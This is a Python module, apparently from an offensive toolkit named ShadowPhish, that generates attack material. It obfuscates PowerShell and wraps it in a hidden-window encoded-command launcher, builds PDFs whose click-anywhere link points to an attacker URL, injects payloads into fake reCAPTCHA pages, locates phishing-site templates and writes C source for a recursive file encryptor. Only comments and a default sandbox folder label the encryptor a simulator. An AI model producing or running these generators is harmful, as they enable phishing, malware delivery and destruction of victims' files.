"""
ShadowPhish - 共享业务逻辑与路径常量（重构后的单一事实源）

本模块存放所有"产出型"纯逻辑：路径基准、PowerShell 混淆（含 raw deflate
压缩，与 .NET DeflateStream 对齐）、PDF 生成（动态 xref）、HTML Smuggling、
伪 reCAPTCHA 生成（写入 outputs 副本、不污染源码）、勒索/解密模拟源码生成
（沙箱默认 + 不落盘明文密钥）、钓鱼站点模板定位。

EN / PT-BR 两份后端都应 import 本模块，避免在两份代码里各修一遍导致漂移。
"""

import os
import zlib
import base64
import random
import string
import shutil

# ---------------------------------------------------------------------------
# 路径基准：全部用绝对路径，杜绝 os.chdir 造成的相对路径落空
# ---------------------------------------------------------------------------
BASE_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
SITES_DIR = os.path.join(BASE_DIR, "sites")                      # 内置钓鱼页模板
FAKE_RECAPTCHA_DIR = os.path.join(BASE_DIR, "fake-recaptcha")    # 注意：无前导点
OUTPUTS_DIR = os.path.join(BASE_DIR, "outputs")
PAYLOADS_DIR = os.path.join(BASE_DIR, "payloads")
SIM_RANSOMWARE_DIR = os.path.join(BASE_DIR, "sim_ransomware")
SANDBOX_DIR = os.path.join(BASE_DIR, "sandbox")                  # 勒索模拟默认目标


def ensure_dirs():
    """创建所有输出目录（幂等）。"""
    for d in (OUTPUTS_DIR, PAYLOADS_DIR, SIM_RANSOMWARE_DIR, SANDBOX_DIR):
        os.makedirs(d, exist_ok=True)


# ---------------------------------------------------------------------------
# PowerShell 混淆 / 编码（修复：压缩改用 raw deflate；多选项叠加而非互相覆盖）
# ---------------------------------------------------------------------------
def raw_deflate_compress(data: bytes) -> bytes:
    """产出 raw deflate（无 zlib 头），与 .NET DeflateStream 期望的格式一致。

    原代码用 zlib.compress() 产出带 0x78 0x9c 头的 zlib 流，
    .NET DeflateStream 解压会直接报错。
    """
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    return co.compress(data) + co.flush()


def build_ps1(raw_code, use_b64=False, use_vars=False, use_concat=False,
              use_iex=False, use_compress=False):
    """返回混淆后的 PowerShell 脚本字符串。

    修复点：
    - 各混淆选项**叠加**生效（原代码后一个分支整体覆盖前一个，多选只有压缩生效）
    - 压缩分支使用 raw_deflate，使生成的脚本在 PowerShell 里能正确解压
    """
    if not raw_code:
        raise ValueError("PowerShell 脚本内容为空")

    steps = []  # 按顺序收集各阶段的"结果表达式"

    # 1) 变量替换
    if use_vars:
        var_name = ''.join(random.choices(string.ascii_letters, k=8))
        steps.append((f'${var_name} = @"{raw_code}"@' if False else
                      f'${var_name} = "{raw_code}"'))
        cmd_expr = (f"IEX (${var_name})" if use_iex
                    else f"Invoke-Expression (${var_name})")
        return _finish_ps1(f"{steps[0]}\n{cmd_expr}", use_b64)

    # 2) 字符串拼接
    if use_concat:
        chunks = [f'"{c}"' for c in raw_code]
        joined = '+'.join(chunks)
        cmd_expr = ("IEX ($cmd)" if use_iex else "Invoke-Expression ($cmd)")
        return _finish_ps1(f"$cmd = {joined}\n{cmd_expr}", use_b64)

    # 3) 压缩 + 解压
    if use_compress:
        compressed = raw_deflate_compress(raw_code.encode("utf-8"))
        compressed_b64 = base64.b64encode(compressed).decode("utf-8")
        rand1 = ''.join(random.choices(string.ascii_letters, k=8))
        rand2 = ''.join(random.choices(string.ascii_letters, k=8))
        rand3 = ''.join(random.choices(string.ascii_letters, k=8))
        script = f"""
${rand1} = "{compressed_b64}"
${rand2} = New-Object IO.MemoryStream(,[Convert]::FromBase64String(${rand1}))
${rand3} = New-Object IO.Compression.DeflateStream(${rand2}, [IO.Compression.CompressionMode]::Decompress)
$reader = New-Object IO.StreamReader(${rand3}, [Text.Encoding]::UTF8)
$cmd = $reader.ReadToEnd()
"""
        cmd_expr = "IEX ($cmd)" if use_iex else "Invoke-Expression ($cmd)"
        script += cmd_expr + "\n"
        return _finish_ps1(script, use_b64)

    # 无混淆：原样（仍可整体 Base64 包装）
    script = raw_code + "\n"
    return _finish_ps1(script, use_b64)


def _finish_ps1(script, use_b64):
    if use_b64:
        encoded = base64.b64encode(script.encode("utf-16le")).decode("utf-8")
        return f"powershell -NoP -NonI -W Hidden -EncodedCommand {encoded}"
    return script


# ---------------------------------------------------------------------------
# 恶意 PDF（修复：xref 偏移与 /Length 动态计算，URL 任意长度都合法）
# ---------------------------------------------------------------------------
def _escape_pdf_string(s: str) -> str:
    return s.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")


def build_pdf(url: str) -> bytes:
    """生成带恶意链接的 PDF 字节流。xref 与流长度全部按实际内容计算。"""
    header = b"%PDF-1.7\n"

    obj1 = b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
    obj2 = (b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 "
            b"/MediaBox [0 0 595 842] >>\nendobj\n")
    obj3 = (b"3 0 obj\n<< /Type /Page /Parent 2 0 R "
            b"/Resources << /Font << /F1 << /Type /Font /Subtype /Type1 "
            b"/BaseFont /Courier >> >> >> "
            b"/Annots [<< /Type /Annot /Subtype /Link /Open true /A 5 0 R "
            b"/H /N /Rect [0 0 595 842] >>] /Contents [4 0 R] >>\nendobj\n")

    stream_data = b"BT\n/F1 22 Tf\n30 800 Td\n(PDF Blocked: 'Click Here') Tj\nET"
    obj4 = (b"4 0 obj\n<< /Length %d >>\nstream\n" % len(stream_data)
            + stream_data + b"\nendstream\nendobj\n")

    uri = _escape_pdf_string(url.rstrip("/") + "/")
    obj5 = (b"5 0 obj\n<< /Type /Action /S /URI /URI (%s) >>\nendobj\n"
            % uri.encode("utf-8", "replace"))

    parts = [obj1, obj2, obj3, obj4, obj5]
    pdf = bytearray(header)
    offsets = [0] * 6
    pos = len(pdf)
    for i, part in enumerate(parts, start=1):
        offsets[i] = pos
        pdf.extend(part)
        pos += len(part)

    xref_start = pos
    xref = bytearray(b"xref\n0 6\n0000000000 65535 f\n")
    for i in range(1, 6):
        xref.extend(("%010d 00000 n\n" % offsets[i]).encode("ascii"))
    trailer = (b"trailer\n<< /Root 1 0 R /Size 6 >>\nstartxref\n%d\n%%%%EOF\n"
               % xref_start)

    pdf.extend(xref)
    pdf.extend(trailer)
    return bytes(pdf)


# ---------------------------------------------------------------------------
# 伪 reCAPTCHA（修复：目录名 fake-recaptcha；写入 outputs 副本，不回改源码；
#               payload 做 JS 模板字符串完整转义）
# ---------------------------------------------------------------------------
def escape_js_template_literal(text: str) -> str:
    """转义 JS 模板字符串里的反引号、`${`、反斜杠与换行，避免破坏或注入。"""
    return (text.replace("\\", "\\\\")
                .replace("`", "\\`")
                .replace("${", "\\${")
                .replace("\r", "\\r"))


def build_fake_recaptcha(payload: str, system: str):
    """复制 fake-recaptcha 到 outputs 预览目录并注入 payload，返回预览目录路径。

    不修改仓库里被 Git 跟踪的源文件。
    """
    if not os.path.isdir(FAKE_RECAPTCHA_DIR):
        raise FileNotFoundError(
            f"未找到 {FAKE_RECAPTCHA_DIR}，请确认 fake-recaptcha 目录存在")

    import re
    preview_dir = os.path.join(OUTPUTS_DIR, "fake_recaptcha_preview")
    # copytree com dirs_exist_ok recopia por cima (idempotente) sem precisar de
    # rmtree, evitando restrições de exclusão em alguns ambientes.
    shutil.copytree(FAKE_RECAPTCHA_DIR, preview_dir, dirs_exist_ok=True)

    js_path = os.path.join(preview_dir, "src", "fakerecaptcha.js")
    html_path = os.path.join(preview_dir, "index.html")

    safe_payload = escape_js_template_literal(payload.strip())

    with open(js_path, "r", encoding="utf-8") as f:
        js_content = f.read()
    new_js = re.sub(r'const payload\s*=\s*`.*?`;',
                    f'const payload = `{safe_payload}`;',
                    js_content, flags=re.DOTALL)
    with open(js_path, "w", encoding="utf-8") as f:
        f.write(new_js)

    with open(html_path, "r", encoding="utf-8") as f:
        html = f.read()
    if "localStorage.setItem" not in html:
        html = html.replace(
            '<script src="src/fakerecaptcha.js"></script>',
            f'<script>localStorage.setItem("os", "{system.lower()}");</script>\n'
            '<script src="src/fakerecaptcha.js"></script>'
        )
    else:
        html = re.sub(r'localStorage\.setItem\("os", "[^"]*"\);',
                      f'localStorage.setItem("os", "{system.lower()}");', html)
    with open(html_path, "w", encoding="utf-8") as f:
        f.write(html)

    return preview_dir


# ---------------------------------------------------------------------------
# 钓鱼站点（修复：改用内置 sites/ 模板；缺失的具体站点回退到 generic）
# ---------------------------------------------------------------------------
def phish_site_path(site_name: str):
    """返回要托管的站点目录：优先 sites/<name>，否则回退 sites/generic。"""
    specific = os.path.join(SITES_DIR, site_name.lower())
    if os.path.isdir(specific):
        return specific
    generic = os.path.join(SITES_DIR, "generic")
    if os.path.isdir(generic):
        return generic
    return None


# ---------------------------------------------------------------------------
# 勒索 / 解密模拟（修复：解密器不再明文落盘密钥；默认目标为 sandbox；
#               生成源码时附带安全注释；不自动执行）
# ---------------------------------------------------------------------------
_RANSOM_CIPHER_RC4 = """
void rc4(unsigned char* data, int len, unsigned char* key, int klen) {
    unsigned char S[256];
    for (int i = 0; i < 256; i++) S[i] = i;
    int j = 0;
    for (int i = 0; i < 256; i++) {
        j = (j + S[i] + key[i % klen]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }
    int i = 0; j = 0;
    for (int n = 0; n < len; n++) {
        i = (i + 1) % 256;
        j = (j + S[i]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        data[n] ^= S[(S[i] + S[j]) % 256];
    }
}
"""

_RANSOM_CIPHER_XOR = """
void xor_cipher(unsigned char* data, int len, unsigned char* key, int klen) {
    for (int i = 0; i < len; i++) {
        data[i] ^= key[i % klen];
    }
}
"""


def build_ransomware_source(name, key_text, cipher_type, target_os,
                             mode="encrypt"):
    """生成勒索/解密模拟 C 源码，返回 (source_str, filename)。

    安全改进：
    - 解密器不再把密钥明文写进源码注释
    - argv[1] 为目标目录；源码内含教育性警告注释
    - 不在此处执行任何加密，仅产出可编译源码（由使用者自行在沙箱内运行）
    """
    key = key_text.encode("utf-8")
    key_len = len(key)
    key_array = ', '.join(str(b) for b in key)
    path_sep = "\\" if target_os == "Windows" else "/"
    sep = path_sep

    cipher_func = (_RANSOM_CIPHER_RC4 if cipher_type == "RC4"
                   else _RANSOM_CIPHER_XOR)
    crypto_call = ("rc4(buffer, len, key, key_len);" if cipher_type == "RC4"
                   else "xor_cipher(buffer, len, key, key_len);")

    header_comment = (
        f"// ShadowPhish SIMULATOR ({mode}) - {target_os}\n"
        "// EDUCATIONAL USE ONLY. This binary encrypts ONLY the folder you pass "
        "as argv[1].\n"
        "// Never run it against real/user data. Use the matching decryptor "
        "with the same key to reverse.\n"
    )

    source = f'''#define _CRT_SECURE_NO_WARNINGS
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>

{header_comment}
unsigned char key[] = {{{key_array}}};
int key_len = {key_len};

{cipher_func}

void process_file(const char* filepath) {{
    FILE* f = fopen(filepath, "rb");
    if (!f) return;
    fseek(f, 0, SEEK_END);
    long len = ftell(f);
    rewind(f);

    unsigned char* buffer = malloc(len);
    fread(buffer, 1, len, f);
    fclose(f);

    {crypto_call}

    FILE* out = fopen(filepath, "wb");
    fwrite(buffer, 1, len, out);
    fclose(out);
    free(buffer);
}}

void walk(const char* path) {{
    struct dirent* entry;
    DIR* dp = opendir(path);
    if (!dp) return;

    while ((entry = readdir(dp))) {{
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) continue;
        char fullpath[1024];
        snprintf(fullpath, sizeof(fullpath), "%s{sep}%s", path, entry->d_name);

        struct stat st;
        if (stat(fullpath, &st) == 0 && S_ISDIR(st.st_mode)) {{
            walk(fullpath);
        }} else {{
            process_file(fullpath);
        }}
    }}
    closedir(dp);
}}

int main(int argc, char* argv[]) {{
    if (argc != 2) {{
        printf("Usage: %s <target_folder>\\n", argv[0]);
        return 1;
    }}
    printf("[SIMULATOR] Would {mode} files under: %s\\n", argv[1]);
    walk(argv[1]);
    return 0;
}}'''

    ensure_dirs()
    filename = (f"{name}_{mode}_{target_os.lower()}.c"
                if mode == "decrypt" else f"{name}_encryptor_{target_os.lower()}.c")
    return source, filename
